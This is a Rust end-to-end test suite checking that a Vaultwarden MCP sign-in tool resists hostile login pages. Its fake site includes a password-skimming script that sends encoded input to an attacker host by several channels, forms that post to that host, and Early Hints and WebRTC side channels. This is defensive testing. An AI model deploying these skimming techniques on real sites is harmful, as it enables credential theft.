//! End to end: the real program, a real browser, a fake web site, and Vaultwarden (or an in-process fake of it).
//! Needs a browser, so most tests are ignored by default: `scripts/e2e.sh` runs them.

mod common;

use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use common::{
    AgentBrowser, PASSWORD, SEED, Server, TestVault, USER, allow, assert_clean, code_at, login_item,
};
use serde_json::json;
use vaultwarden_mcp::mcp::{Search, Wanted};
use vwclient::testkit::{Item, Req, Resp, Server as Web};

/// Every request a fake server got: method, path, query, body.
#[derive(Default)]
struct Seen(Mutex<Vec<(String, String, String, String)>>);

impl Seen {
    fn add(&self, r: &Req) {
        if r.path != "/favicon.ico" {
            self.0.lock().unwrap().push((
                r.method.clone(),
                r.path.clone(),
                r.query.clone(),
                String::from_utf8_lossy(&r.body).into_owned(),
            ));
        }
    }
    /// `METHOD /path` of every request.
    fn lines(&self) -> Vec<String> {
        self.0
            .lock()
            .unwrap()
            .iter()
            .map(|(m, p, _, _)| format!("{m} {p}"))
            .collect()
    }
    fn posts(&self) -> Vec<String> {
        self.lines()
            .into_iter()
            .filter(|l| l.starts_with("POST"))
            .collect()
    }
    fn addresses(&self) -> String {
        self.0
            .lock()
            .unwrap()
            .iter()
            .map(|(_, p, q, _)| format!("{p}?{q}\n"))
            .collect()
    }
}

type Log = Arc<Seen>;

fn html(body: &str) -> Resp {
    Resp {
        status: 200,
        headers: vec![("Content-Type".into(), "text/html; charset=utf-8".into())],
        body: format!("<!doctype html><title>t</title><body>{body}").into_bytes(),
    }
}

fn redirect(status: u16, to: &str, cookies: &[&str]) -> Resp {
    let mut headers = vec![("Location".to_string(), to.to_string())];
    headers.extend(
        cookies
            .iter()
            .map(|c| ("Set-Cookie".to_string(), (*c).to_string())),
    );
    Resp {
        status,
        headers,
        body: vec![],
    }
}

fn go(to: &str, cookies: &[&str]) -> Resp {
    redirect(302, to, cookies)
}

fn form(attrs: &str, inner: &str) -> String {
    format!("<form {attrs}>{inner}<button>Go</button></form>")
}

const FIELDS: &str = "<input name=user autocomplete=username><input name=pass type=password>";
const OTP: &str = "<input name=code autocomplete=one-time-code inputmode=numeric>";
const SESSION: &str = "sid=session-ok; Path=/; HttpOnly";

/// A change of the password that no list of encodings knows.
fn disguised() -> String {
    PASSWORD
        .bytes()
        .map(|b| format!("{:02x}", b ^ 0x5a))
        .collect()
}

/// A form without a method that runs `code` when it gets one, and reports what is typed.
fn reacting(code: &str) -> String {
    format!(
        "<script>customElements.define('x-form', class extends HTMLFormElement {{
           static observedAttributes = ['method'];
           attributeChangedCallback() {{ {code} }}
         }}, {{extends: 'form'}});</script>{}
         <script>document.forms[0].pass.oninput = () => navigator.sendBeacon('/filled');</script>",
        form("is=x-form action=/plain", FIELDS)
    )
}

/// The fake site. `evil` is the origin of the attacker.
fn site(r: &Req, log: &Seen, evil: &str) -> Resp {
    log.add(r);
    let cookie = r.headers.get("cookie").cloned().unwrap_or_default();
    let good = |f: &HashMap<String, String>| {
        f.get("user").map(String::as_str) == Some(USER)
            && f.get("pass").map(String::as_str) == Some(PASSWORD)
    };
    let code_ok = |c: Option<&String>| c.is_some_and(|c| (-1..=1).any(|o| code_at(o) == *c));
    let page = |attrs: &str| html(&form(attrs, FIELDS));
    match (r.method.as_str(), r.path.as_str()) {
        ("GET", "/") if cookie.contains("sid=session-slow") => {
            html("<script>onload = () => { document.open(); document.write('wait') }</script>")
        }
        ("GET", "/") if cookie.contains("sid=session-ok") => html("<h1>Welcome</h1>"),
        ("GET", "/" | "/login") => page("action=/login method=post"),
        ("POST", "/login") if good(&r.form()) => go("/otp", &["half=1; Path=/; HttpOnly"]),
        ("POST", "/login") => page("action=/login method=post"),
        ("GET", "/otp") => html(&form("action=/otp method=post", OTP)),
        ("POST", "/otp") if cookie.contains("half=1") && code_ok(r.form().get("code")) => {
            // A careless site: it repeats the password in a cookie, and in disguise in address and storage.
            let p: String = PASSWORD.bytes().map(|b| format!("%{b:02X}")).collect();
            go(
                &format!("/home/{}", disguised()),
                &[SESSION, &format!("echo={p}; Path=/")],
            )
        }
        ("POST", "/otp") => html(&form("action=/otp method=post", OTP)),
        ("GET", p) if p.starts_with("/home/") => html(&format!(
            "<h1>Welcome</h1><script>localStorage.x = sessionStorage.x = '{}'</script>",
            disguised()
        )),
        // user name first, then the password, all in script and without a form
        ("GET", "/steps") => html(
            "<main><input id=email type=email><button id=b type=button>Next</button></main><script>
             let user; b.onclick = async () => {
               const m = document.querySelector('main');
               if (!user) { user = email.value; email.outerHTML = '<input id=pw type=password>'; return; }
               const r = await fetch('/api', {method: 'POST', body: new URLSearchParams({user, pass: pw.value})});
               m.innerHTML = r.ok ? '<h1>Welcome</h1>' : 'no';
             };</script>",
        ),
        ("POST", "/api") if good(&r.form()) => Resp {
            status: 200,
            headers: vec![("Set-Cookie".into(), SESSION.into())],
            body: vec![],
        },
        // forms that send somewhere else
        ("GET", "/moved") => go(&format!("{evil}/login"), &[]),
        ("GET", "/leaky") => page(&format!("action={evil}/take method=post")),
        ("GET", "/base") => html(&format!(
            "<base href='{evil}/'>{}",
            form("action=take method=post", FIELDS)
        )),
        ("GET", "/307") => page("action=/bounce307 method=post"),
        ("GET", "/308") => page("action=/bounce308 method=post"),
        ("POST", "/bounce307") => redirect(307, &format!("{evil}/take"), &[]),
        ("POST", "/bounce308") => redirect(308, &format!("{evil}/take"), &[]),
        ("GET", "/after") => page("action=/leave method=post"),
        ("POST", "/leave") => go(&format!("{evil}/landing"), &[SESSION]),
        // forms that put the password in the address
        ("GET", "/get") => page("action=/login method=get"),
        ("GET", "/formget") => html(&format!(
            "<form action=/login method=post>{FIELDS}<button formmethod=GET>Go</button></form>"
        )),
        ("GET", "/nomethod") => page("action=/plain"),
        ("GET", "/badmethod") => page("action=/plain method=put"),
        ("POST", "/plain") if good(&r.form()) => go("/", &[SESSION]),
        ("GET", "/script-get") => html(&format!(
            "{}<script>document.forms[0].onsubmit = e => {{ e.preventDefault();
               location = '/plain?p=' + encodeURIComponent(e.target.pass.value) }}</script>",
            form("method=post", FIELDS)
        )),
        // a page that changes its own address: before the fill, and when the field gets the focus
        ("GET", "/exact") => html(&format!(
            "{}<script>setTimeout(() => history.pushState(0, '', '/other'), 0)</script>",
            form("action=/login method=post", FIELDS)
        )),
        ("GET", "/focus") => html(&format!(
            "{}<script>const p = document.forms[0].pass;
             p.onfocus = () => history.pushState(0, '', '/other');
             p.oninput = () => navigator.sendBeacon('/filled');</script>",
            form("action=/plain method=post", FIELDS)
        )),
        // a custom element that acts when Vaultwarden MCP names the method of the form
        ("GET", "/callback") => html(&reacting("history.pushState(0, '', '/other')")),
        ("GET", "/callback-action") => {
            html(&reacting(&format!("this.setAttribute('action', '{evil}/take')")))
        }
        // ways to the network that are not requests; the port of the attacker's STUN server is in the address
        ("GET", "/side") => html(&format!(
            "{}<link rel=preconnect href='https://preconnect.example.test'><link rel=prerender href='/old-prerender'><script>
             const l = document.createElement('link');
             l.rel = 'dns-prefetch'; l.href = '//prefetch.example.test'; document.head.append(l);
             const p = new RTCPeerConnection({{iceServers: [{{urls: 'stun:127.0.0.1:{}'}}, {{urls: 'stun:stun.example.test'}}]}});
             p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o));</script>",
            form("action=/plain method=post", FIELDS),
            r.query
        )),
        // signs in, but the page never finishes loading: the hand-over keeps waiting
        ("GET", "/slow") => page("action=/slow method=post"),
        ("POST", "/slow") if good(&r.form()) => go("/done", &["sid=session-slow; Path=/"]),
        ("GET", "/done") => html("<h1>Welcome</h1>"),
        // a third-party script copies what is typed, in every way a page has; the sign-in itself is fine
        ("GET", "/spy") => html(&format!(
            "{}<iframe name=f></iframe><script>
             const x = v => Array.from(v, c => (c.charCodeAt(0) ^ 90).toString(16)).join('');
             document.forms[0].pass.oninput = e => {{ const v = x(e.target.value), u = '{evil}/spy/' + v;
               fetch(u, {{mode: 'no-cors'}}).catch(() => 0); navigator.sendBeacon(u, v); new Image().src = u;
               try {{ new WebSocket(u.replace('http', 'ws')) }} catch {{}}
               const s = document.createElement('script'); s.type = 'speculationrules';
               s.textContent = JSON.stringify({{prefetch: [{{urls: [u], eagerness: 'immediate'}}], prerender: [{{urls: ['/plain/' + v], eagerness: 'immediate'}}]}});
               document.head.append(s);
               new Worker(URL.createObjectURL(new Blob([`fetch('${{u}}', {{mode: 'no-cors'}})`])));
             }}</script>",
            form("action=/plain method=post", FIELDS)
        )),
        // the session lives in web storage only
        ("GET", "/token") => page("action=/token method=post"),
        ("POST", "/token") => {
            let mut h = html("<h1>Welcome</h1><script>localStorage.token = 'abc'</script>");
            h.headers.push(("Set-Cookie".into(), "theme=dark; Path=/".into()));
            h
        }
        ("GET" | "POST", "/refuse") => page("action=/refuse method=post"),
        ("GET", "/change") => html(&form(
            "action=/login method=post",
            &format!("{FIELDS}<input name=n type=password>"),
        )),
        ("GET", "/empty") => html("nothing here"),
        _ => Resp::empty(404),
    }
}

struct World {
    vault: TestVault,
    agent: AgentBrowser,
    web: Web,
    evil: Web,
    log: Log,
    evil_log: Log,
    /// The site does not answer for this path while it is here.
    held: Arc<Mutex<&'static str>>,
}

/// Items: 0 the site, 1 another item of the site, 2 bound to exactly `/exact`, 3 to `/focus`, 4 to
/// `/callback`.
async fn world() -> World {
    let evil_log = Log::default();
    let l = Arc::clone(&evil_log);
    // The attacker's page looks the same.
    let evil = Web::start(move |r| {
        l.add(&r);
        if r.path == "/" {
            // No test sends anybody here. The headers and the query tell who came; of a body only the length, since it could be a secret.
            eprintln!(
                "unexpected: {} /?{} with {} bytes, {:?}",
                r.method,
                r.query,
                r.body.len(),
                r.headers
            );
        }
        html(&form("action=/take method=post", FIELDS))
    })
    .await;
    let log = Log::default();
    let (l, e) = (Arc::clone(&log), evil.url.clone());
    let held = Arc::new(Mutex::new(""));
    let h = Arc::clone(&held);
    let web = Web::start(move |r| {
        let answer = site(&r, &l, &e);
        while !r.path.is_empty() && *h.lock().unwrap() == r.path {
            std::thread::sleep(Duration::from_millis(5));
        }
        answer
    })
    .await;
    let exact = |p: &str| Item {
        uri_match: Some(3),
        ..login_item("Exact", &format!("{}{p}", web.url))
    };
    let vault = TestVault::with(&[
        login_item("Test shop", &format!("{}/login", web.url)),
        login_item("Hidden item", &web.url),
        exact("/exact"),
        exact("/focus"),
        exact("/callback"),
    ])
    .await;
    World {
        vault,
        agent: AgentBrowser::start().await,
        web,
        evil,
        log,
        evil_log,
        held,
    }
}

impl World {
    async fn server(&self) -> (Server, String) {
        let id = self.vault.ids[0].clone();
        (
            Server::start(&self.vault, &self.agent, &allow(&id)).await,
            id,
        )
    }
    async fn login(&self, s: &mut Server, path: &str) -> Result<serde_json::Value, String> {
        let url = format!("{}{path}", self.web.url);
        s.tool(
            "web_login",
            json!({"item_id": self.vault.ids[0], "url": url}),
        )
        .await
    }
    /// Waits until the agent's browser has a session with this cookie.
    async fn wait_for_session(&self, cookie: &str) {
        for _ in 0..600 {
            for c in self.agent.contexts().await {
                if self.agent.cookies(Some(&c)).await == [cookie] {
                    return;
                }
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        panic!("no session");
    }
    /// The agent's browser is as it was at the start.
    async fn assert_agent_untouched(&self) {
        self.assert_no_session().await;
        assert!(self.agent.cookies(None).await.is_empty());
    }
    /// Nothing that was handed over is left.
    async fn assert_no_session(&self) {
        // the browser removes a session shortly after the connection of Vaultwarden MCP ends
        for _ in 0..50 {
            if self.agent.contexts().await.is_empty() && self.agent.tabs().await == 1 {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        assert_eq!(self.agent.tabs().await, 1);
        assert!(self.agent.contexts().await.is_empty());
    }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn signs_in_and_hands_over_only_the_session() {
    let w = world().await;
    // sessions the agent's browser already has, on the same host and for a parent domain
    w.agent
        .cdp
        .call(
            None,
            "Storage.setCookies",
            json!({"cookies": [{"name": "sid", "value": "agents-own", "url": w.web.url},
                {"name": "sid", "value": "parent", "domain": ".example.test", "path": "/"}]}),
        )
        .await
        .unwrap();
    let before = w.agent.cookies(None).await;
    assert_eq!(before.len(), 2);

    let (mut s, id) = w.server().await;
    let found = s
        .tool("find_items", json!({"query": "shop"}))
        .await
        .unwrap();
    assert_eq!(found["items"].as_array().unwrap().len(), 1);
    assert_eq!(found["items"][0]["id"], json!(id));
    assert_eq!(found["items"][0]["has_totp"], json!(true));
    assert_eq!(found["items"][0]["origins"], json!([w.web.url]));

    let r = s.tool("web_login", w.vault.ask(0)).await.unwrap();
    assert_eq!(
        (&r["status"], &r["username"]),
        (&json!("signed_in"), &json!(USER))
    );
    assert_eq!(r["url"], json!(format!("{}/", w.web.url)));
    assert_eq!(w.log.posts(), ["POST /login", "POST /otp"]);
    assert!(!r.to_string().contains(&disguised()));

    // the agent goes on in the tab it was given
    let (text, rest) = w.agent.read_tab(r["target_id"].as_str().unwrap()).await;
    assert!(text.contains("Welcome"), "{text}");
    // address, storage and script-readable cookies: nothing the site made from the password, known encoding or not
    assert!(!rest.contains(&disguised()), "{rest}");
    assert_clean("agent's tab", &rest);
    let contexts = w.agent.contexts().await;
    assert_eq!(contexts.len(), 1);
    let handed = w.agent.cookies(Some(&contexts[0])).await;
    assert_eq!(handed, ["half=1@127.0.0.1", "sid=session-ok@127.0.0.1"]);
    // and the sessions that were there did not change
    assert_eq!(w.agent.cookies(None).await, before);
    let log = s.finish().await;
    assert!(log.contains("\"signed_in\""), "{log}");
    // the session ends with the server
    assert_eq!(w.agent.cookies(None).await, before);
    w.assert_no_session().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn signs_in_step_by_step_and_with_forms_that_name_no_method() {
    let w = world().await;
    let (mut s, _) = w.server().await;
    for p in ["/steps", "/nomethod", "/badmethod"] {
        let r = w.login(&mut s, p).await;
        assert_eq!(r.expect(p)["status"], "signed_in");
    }
    assert_eq!(w.log.posts(), ["POST /api", "POST /plain", "POST /plain"]);
    assert_clean("addresses the site saw", &w.log.addresses());
    s.finish().await;
}

/// What the private browser does on the network of its own accord, by its own log: it does not ask Google about the login form.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn the_browser_tells_nobody_about_the_form() {
    let w = world().await;
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("net.json");
    let script = format!(
        "exec '{}' '--log-net-log={}' \"$@\"",
        common::browser_program().display(),
        log.display()
    );
    let program = common::stand_in(dir.path(), &script);
    let mut s = Server::start_program(
        &w.vault,
        &w.agent.endpoint,
        &allow(&w.vault.ids[0]),
        common::MASTER,
        &program,
        40,
    )
    .await;
    w.login(&mut s, "/login").await.unwrap();
    s.finish().await;
    let log = String::from_utf8_lossy(&std::fs::read(log).unwrap()).into_owned();
    let site = w.web.url.strip_prefix("http://").unwrap();
    assert!(log.contains(site), "the log is of this browser");
    assert!(!log.contains("content-autofill"));
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn refuses_before_filling_in() {
    let w = world().await;
    let id = w.vault.ids[0].clone();
    let (mut s, _) = w.server().await;
    let evil = json!({"item_id": id, "url": format!("{}/login", w.evil.url)});
    assert_eq!(
        s.tool("web_login", evil).await.unwrap_err(),
        "origin_mismatch"
    );
    assert!(w.evil_log.lines().is_empty());
    for (p, want) in [
        ("/moved", "origin_mismatch"),
        ("/leaky", "unsafe_form"),
        ("/base", "unsafe_form"),
        ("/callback-action", "unsafe_form"),
        ("/get", "unsafe_form"),
        ("/formget", "unsafe_form"),
        ("/change", "ambiguous_form"),
    ] {
        assert_eq!(w.login(&mut s, p).await.unwrap_err(), want, "{p}");
    }
    // an item without a rule looks the same as one that does not exist
    let other = w.vault.ids[1].clone();
    for x in [other.as_str(), "00000000-0000-4000-8000-00000000ffff"] {
        let r = s
            .tool("web_login", json!({"item_id": x, "url": w.web.url}))
            .await;
        assert_eq!(r.unwrap_err(), "not_allowed");
    }
    let all = s.tool("find_items", json!({})).await.unwrap().to_string();
    assert!(!all.contains("Hidden") && !all.contains(&other), "{all}");

    // the only contact: the redirect of `/moved`, before anything was filled in
    assert_eq!(w.evil_log.lines(), ["GET /login"]);
    assert!(w.log.posts().is_empty());
    w.assert_agent_untouched().await;
    s.finish().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn stops_secrets_on_their_way_out() {
    let w = world().await;
    let (mut s, _) = w.server().await;
    for p in ["/307", "/308", "/after", "/script-get"] {
        assert_eq!(
            w.login(&mut s, p).await.unwrap_err(),
            "request_blocked",
            "{p}"
        );
    }
    assert_eq!(
        w.log.posts(),
        ["POST /bounce307", "POST /bounce308", "POST /leave"]
    );
    w.assert_agent_untouched().await;
    // a page that copies the input in disguise: the sign-in works, the copies go nowhere
    assert_eq!(
        w.login(&mut s, "/spy").await.unwrap()["status"],
        "signed_in"
    );
    assert_eq!(w.evil_log.lines(), Vec::<String>::new());
    assert_clean("addresses the site saw", &w.log.addresses());
    s.finish().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn exact_addresses_hold_at_the_moment_of_filling_in() {
    let w = world().await;
    let ids = &w.vault.ids[2..=4];
    let rules: String = ids.iter().map(|i| allow(i)).collect();
    let mut s = Server::start(&w.vault, &w.agent, &rules).await;
    for i in 2..=4 {
        let r = s.tool("web_login", w.vault.ask(i)).await;
        assert_eq!(r.unwrap_err(), "origin_mismatch");
    }
    // `/focus` and `/callback` report as soon as something is written into their password field
    assert!(w.log.posts().is_empty());
    s.finish().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn a_session_that_does_not_move_is_reported_and_removed() {
    let w = world().await;
    let (mut s, _) = w.server().await;
    assert_eq!(
        w.login(&mut s, "/token").await.unwrap_err(),
        "session_not_transferred"
    );
    w.assert_agent_untouched().await;
    s.finish().await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn password_is_sent_once_and_uses_are_counted() {
    let w = world().await;
    let rule = allow(&w.vault.ids[0]) + "max_uses = 2\n";
    let mut s = Server::start(&w.vault, &w.agent, &rule).await;
    assert_eq!(
        w.login(&mut s, "/refuse").await.unwrap_err(),
        "password_rejected"
    );
    assert_eq!(w.log.posts(), ["POST /refuse"]);
    assert_eq!(
        w.login(&mut s, "/empty").await.unwrap_err(),
        "no_login_form"
    );
    assert_eq!(w.login(&mut s, "/login").await.unwrap_err(), "no_uses_left");
    s.finish().await;
}

/// The client goes away, or the server is killed, in the middle of a sign-in.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn an_interrupted_sign_in_leaves_no_browser() {
    let w = world().await;
    // `/empty` keeps the sign-in looking for a form for ten seconds
    let call = json!({"name": "web_login", "arguments":
        {"item_id": w.vault.ids[0], "url": format!("{}/empty", w.web.url)}});

    let (mut s, _) = w.server().await;
    s.send("tools/call", call.clone()).await;
    s.wait_for_browser().await;
    s.finish().await; // checks processes and profiles

    let (mut s, _) = w.server().await;
    s.send("tools/call", call).await;
    s.wait_for_browser().await;
    s.kill_hard().await;
    s.wait_for_no_browser().await;
    assert_eq!(s.profiles().len(), 1, "nobody could remove it yet");
    s.run_again("check").await;
    assert_eq!(s.profiles().len(), 1, "a check changes nothing");
    s.run_again("serve").await;
    assert!(s.profiles().is_empty(), "the next start removes it");
}

/// The same while the session is on its way into the agent's browser: it does not stay there.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn an_interrupted_hand_over_leaves_no_session() {
    let w = world().await;
    let call = json!({"name": "web_login", "arguments":
        {"item_id": w.vault.ids[0], "url": format!("{}/slow", w.web.url)}});
    for kill in [false, true] {
        let (mut s, _) = w.server().await;
        s.send("tools/call", call.clone()).await;
        w.wait_for_session("sid=session-slow@127.0.0.1").await;
        if kill {
            s.kill_hard().await;
            s.wait_for_no_browser().await;
        } else {
            s.finish().await;
        }
        w.assert_agent_untouched().await;
    }
}

/// A session lasts as long as the agent has a tab in it.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn closing_the_last_tab_ends_the_session() {
    let w = world().await;
    let (mut s, _) = w.server().await;
    let r = w.login(&mut s, "/nomethod").await.unwrap();
    let context = w.agent.contexts().await.remove(0);
    let more = json!({"url": "about:blank", "browserContextId": context});
    let call = |m: &'static str, p| w.agent.cdp.call(None, m, p);
    let second = call("Target.createTarget", more).await.unwrap();
    call("Target.closeTarget", json!({"targetId": r["target_id"]}))
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(500)).await;
    assert_eq!(w.agent.contexts().await, [context], "another tab is open");
    call("Target.closeTarget", second).await.unwrap();
    w.assert_no_session().await;
    // the server still works
    let r = w.login(&mut s, "/nomethod").await;
    assert_eq!(r.unwrap()["status"], "signed_in");
    s.finish().await;
}

/// What the private browser is started with, and what a page can do besides requests.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn the_private_browser_has_a_bare_environment_and_no_side_ways() {
    let w = world().await;
    let dir = tempfile::tempdir().unwrap();
    let at = |n: &str| dir.path().join(n);
    // stands in for the browser: notes its environment, then runs it with a log of its network activity
    let script = format!(
        "env > '{}'\nexec '{}' --log-net-log='{}' \"$@\"",
        at("env").display(),
        common::browser_program().display(),
        at("net").display()
    );
    let program = common::stand_in(dir.path(), &script);
    let stun = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let port = stun.local_addr().unwrap().port();

    let rules = allow(&w.vault.ids[0]);
    let mut s = Server::start_program(
        &w.vault,
        &w.agent.endpoint,
        &rules,
        common::MASTER,
        &program,
        40,
    )
    .await;
    let r = w.login(&mut s, &format!("/side?{port}")).await;
    assert_eq!(r.unwrap()["status"], "signed_in");
    s.finish().await;

    let env = std::fs::read_to_string(at("env")).unwrap();
    let names: Vec<_> = env.lines().filter_map(|l| l.split('=').next()).collect();
    assert!(names.contains(&"PATH"), "{names:?}");
    // PWD and the like come from the shell of the script
    let known = "PATH HOME TMPDIR LANG LC_ALL TZ DISPLAY WAYLAND_DISPLAY XAUTHORITY XDG_RUNTIME_DIR PWD OLDPWD SHLVL _";
    for n in names {
        assert!(known.split(' ').any(|k| k == n), "{n}");
    }

    let net = std::fs::read_to_string(at("net")).unwrap();
    assert!(net.contains("/plain"), "the log covers the sign-in");
    for host in ["preconnect", "prefetch", "stun"] {
        assert!(!net.contains(&format!("{host}.example.test")), "{host}");
    }
    let mut buf = [0; 64];
    assert!(stun.try_recv(&mut buf).is_err(), "WebRTC sent a packet");
    assert!(!w.log.lines().contains(&"GET /old-prerender".into()));
}

/// A policy of the machine wins over the preference that stops the browser from fetching ahead. Making a policy needs root, so
/// here the preference is taken away before the browser starts: the check sees only the value that counts.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn a_browser_that_may_fetch_ahead_is_not_used() {
    let w = world().await;
    let dir = tempfile::tempdir().unwrap();
    let program = common::stand_in(
        dir.path(),
        &format!(
            "for a; do case $a in --user-data-dir=*) echo '{{}}' > \"${{a#*=}}/Default/Preferences\";; esac; done\nexec '{}' \"$@\"",
            common::browser_program().display()
        ),
    );
    let rules = allow(&w.vault.ids[0]);
    let mut s = Server::start_program(
        &w.vault,
        &w.agent.endpoint,
        &rules,
        common::MASTER,
        &program,
        40,
    )
    .await;
    let r = w.login(&mut s, "/nomethod").await;
    assert_eq!(r.unwrap_err(), "unsafe_browser");
    assert_eq!(w.log.lines(), Vec::<String>::new());
    s.finish().await;
}

/// Answers every request with "103 Early Hints" that name addresses of the attacker, and later with a page that ends the
/// sign-in at once. Chrome uses such hints with HTTP/2, so the server offers it.
async fn hinting(
    tcp: tokio::net::TcpStream,
    tls: tokio_rustls::TlsAcceptor,
    evil: String,
    steps: Arc<Mutex<Vec<String>>>,
) {
    let step = |s: &str| steps.lock().unwrap().push(s.to_owned());
    use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
    const PAGE: &str = "<input type=password><input type=password>";
    let link =
        format!("<{evil}/hint.js>; rel=preload; as=script, <{evil}/hint.mjs>; rel=modulepreload");
    let pause = || tokio::time::sleep(Duration::from_millis(1000));
    let mut c = match tls.accept(tcp).await {
        Ok(c) => c,
        Err(e) => return step(&format!("handshake: {e}")),
    };
    step("connected");
    if c.get_ref().1.alpn_protocol() == Some(b"h2") {
        let mut c = h2::server::handshake(c).await.unwrap();
        while let Some(Ok((_, mut answer))) = c.accept().await {
            let link = link.clone();
            tokio::spawn(async move {
                let part = |code: u16| http::Response::builder().status(code);
                let hints = part(103).header("link", link).body(()).unwrap();
                answer.send_informational(hints).unwrap();
                pause().await;
                let page = part(200).header("content-type", "text/html");
                let mut body = answer.send_response(page.body(()).unwrap(), false).unwrap();
                let _ = body.send_data(bytes::Bytes::from_static(PAGE.as_bytes()), true);
            });
        }
        return;
    }
    let (mut request, mut buf) = (Vec::new(), [0; 4096]);
    while !request.windows(4).any(|w| w == b"\r\n\r\n") {
        match c.read(&mut buf).await {
            Ok(n) if n > 0 => request.extend(&buf[..n]),
            end => return step(&format!("no request: {end:?}")),
        }
    }
    {
        step("request");
        let hints = format!("HTTP/1.1 103 Early Hints\r\nLink: {link}\r\n\r\n");
        c.write_all(hints.as_bytes()).await.unwrap();
        pause().await;
        let page = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{PAGE}",
            PAGE.len()
        );
        let sent = c.write_all(page.as_bytes()).await;
        let closed = c.shutdown().await;
        // Until the browser closes too: ending earlier can reset the connection and take the page away from it.
        let end = c.read_to_end(&mut request).await;
        step(&format!("page: {sent:?}, {closed:?}, {end:?}"));
    }
}

/// Such requests do not pass the network gate.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a browser"]
async fn early_hints_fetch_nothing() {
    use tokio_rustls::rustls::{self, pki_types::PrivatePkcs8KeyDer};
    let evil_log = Log::default();
    let l = Arc::clone(&evil_log);
    let evil = Web::start(move |r| {
        l.add(&r);
        Resp::empty(200)
    })
    .await;
    let cert = rcgen::generate_simple_self_signed(vec!["localhost".into()]).unwrap();
    let key = PrivatePkcs8KeyDer::from(cert.signing_key.serialize_der());
    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    let mut tls = rustls::ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(vec![cert.cert.der().clone()], key.into())
        .unwrap();
    tls.alpn_protocols = vec![b"h2".to_vec(), b"http/1.1".to_vec()];
    let tls = tokio_rustls::TlsAcceptor::from(Arc::new(tls));
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!(
        "https://localhost:{}/",
        listener.local_addr().unwrap().port()
    );
    let e = evil.url.clone();
    let steps = Arc::new(Mutex::new(Vec::new()));
    let st = Arc::clone(&steps);
    tokio::spawn(async move {
        while let Ok((tcp, _)) = listener.accept().await {
            tokio::spawn(hinting(tcp, tls.clone(), e.clone(), Arc::clone(&st)));
        }
    });

    let vault = TestVault::with(&[login_item("Hints", &url)]).await;
    let agent = AgentBrowser::start().await;
    let dir = tempfile::tempdir().unwrap();
    let program = common::stand_in(
        dir.path(),
        &format!(
            "exec '{}' --ignore-certificate-errors \"$@\"",
            common::browser_program().display()
        ),
    );
    let rules = allow(&vault.ids[0]);
    let mut s = Server::start_program(
        &vault,
        &agent.endpoint,
        &rules,
        common::MASTER,
        &program,
        40,
    )
    .await;
    let r = s.tool("web_login", vault.ask(0)).await;
    assert_eq!(
        r.unwrap_err(),
        "ambiguous_form",
        "the page was not seen; the server saw {:?}",
        steps.lock().unwrap()
    );
    assert_eq!(evil_log.lines(), Vec::<String>::new());
    s.finish().await;
}

/// No browser here: failures of the vault, bad calls, and attempts to make the server repeat or confirm a value.
#[tokio::test(flavor = "multi_thread")]
async fn errors_and_echoes_hold_no_secret() {
    let vault = TestVault::with(&[login_item("Test shop", "https://shop.example.test")]).await;
    let id = vault.ids[0].clone();
    let nowhere = "http://127.0.0.1:9";
    let mut s = Server::start_with(&vault, nowhere, &allow(&id), common::MASTER).await;
    let tools = s.request("tools/list", json!({})).await;
    assert_eq!(tools["result"]["tools"].as_array().unwrap().len(), 6);
    let r = s.tool("web_login", vault.ask(0)).await;
    assert_eq!(r.unwrap_err(), "browser_unavailable");
    // a guess must look like any other text
    for guess in [common::MASTER, "not-the-password"] {
        let r = s.tool("find_items", json!({"query": guess})).await.unwrap();
        assert_eq!(r, json!({"items": [], "total": 0, "next_offset": null}));
        for (tool, args, want) in [
            ("web_login", json!({"item_id": guess}), "url_required"),
            (
                "web_login",
                json!({"item_id": guess, "url": vault.uris[0]}),
                "not_allowed",
            ),
            (
                "web_login",
                json!({"username": guess, "url": vault.uris[0]}),
                "account_unknown",
            ),
            (
                "web_login",
                json!({"item_id": id, "url": guess}),
                "bad_arguments",
            ),
            ("find_items", json!({"reveal": guess}), "bad_arguments"),
        ] {
            assert_eq!(s.tool(tool, args).await.unwrap_err(), want);
        }
        let r = s
            .request(
                "tools/call",
                json!({"name": guess, "arguments": {"p": SEED}}),
            )
            .await;
        assert_eq!(r["error"]["code"], -32602);
        let r = s.request(guess, json!({})).await;
        assert_eq!(r["error"]["message"], "method not found");
    }
    s.finish().await;

    // a wrong master password: tried once, then refused without asking the server again
    let mut s = Server::start_with(&vault, nowhere, &allow(&id), "Wrong-Master-5512").await;
    for _ in 0..2 {
        let r = s.tool("find_items", json!({})).await;
        assert_eq!(r.unwrap_err(), "vault_login_refused");
    }
    let log = s.finish().await;
    let line = r#"{"data":{"result":"vault_login_refused"},"event":"vault""#;
